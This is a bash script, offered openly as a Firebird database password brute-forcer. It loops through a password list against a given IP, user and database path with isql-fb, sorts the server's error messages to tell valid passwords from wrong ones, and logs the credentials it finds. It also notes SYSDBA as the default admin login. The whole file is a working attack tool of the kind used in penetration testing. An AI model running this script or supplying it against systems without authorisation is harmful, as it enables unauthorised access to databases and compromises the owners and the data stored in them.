#!/usr/bin/env bash

# 🔐 Firebird password brute-forcer for 1 user & 1 database path
# Usage: ./isql_pass_enum.sh <IP> <USERNAME> <DB_PATH> <passwords.txt>

IP="$1"
USER="$2"
DB_PATH="$3"
PASS_FILE="$4"

if [[ $# -lt 4 || ! -f "$PASS_FILE" ]]; then
  echo "Usage: $0 <IP> <USERNAME> <DB_PATH> <passwords.txt>"
  echo ""
  echo "Info: default admin login is SYSDBA"
  exit 1
fi

DELAY=1
LOG_DIR="results_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$LOG_DIR"
LOG_ALL="$LOG_DIR/all_attempts.log"
LOG_FOUND="$LOG_DIR/found.log"

echo "[*] IP: $IP"
echo "[*] User: $USER"
echo "[*] DB Path: $DB_PATH"
echo "[*] Starting at $(date)"
echo "Logs: $LOG_DIR"

i=0
while IFS= read -r PASS || [[ -n "$PASS" ]]; do
  ((i++))
  PASS_CLEANED=$(echo -n "$PASS" | tr -d '\r\n')

  echo -ne "[$i] 🔍 Trying: $PASS_CLEANED ... "

  OUTPUT=$(isql-fb -u "$USER" -p "$PASS_CLEANED" "$IP:$DB_PATH" -q -i /dev/null 2>&1)
  STATUS=$?

  if [[ $STATUS -eq 0 ]]; then
    echo -e "✅ SUCCESS"
    echo "[SUCCESS] $USER:$PASS_CLEANED" | tee -a "$LOG_FOUND"
    echo "$OUTPUT" >> "$LOG_DIR/success_output.log"
    break
  elif echo "$OUTPUT" | grep -q "Your user name and password are not defined"; then
    echo -e "❌ WRONG PASSWORD"
    echo "[WRONG] $USER:$PASS_CLEANED" >> "$LOG_ALL"
  elif echo "$OUTPUT" | grep -q "No such file or directory"; then
    echo -e "⚠️ VALID PASSWORD, but file not found"
    echo "[VALID_PASS_FILE_MISSING] $USER:$PASS_CLEANED" | tee -a "$LOG_FOUND"
    echo "$OUTPUT" >> "$LOG_DIR/missing_file.log"
    break
  elif echo "$OUTPUT" | grep -q "SEC_ACCESS_DENIED"; then
    echo -e "🚫 VALID PASSWORD, but access denied by trigger"
    echo "[VALID_PASS_TRIGGER_BLOCK] $USER:$PASS_CLEANED" | tee -a "$LOG_FOUND"
    echo "$OUTPUT" >> "$LOG_DIR/trigger_block.log"
    break
  else
    echo -e "🌀 UNKNOWN ERROR"
    echo "[UNKNOWN] $USER:$PASS_CLEANED" >> "$LOG_ALL"
    echo "[$USER:$PASS_CLEANED]" >> "$LOG_DIR/unknown.log"
    echo "$OUTPUT" >> "$LOG_DIR/unknown.log"
  fi

  sleep "$DELAY"
done < "$PASS_FILE"

echo -e "\n🔚 Done. See logs in $LOG_DIR"

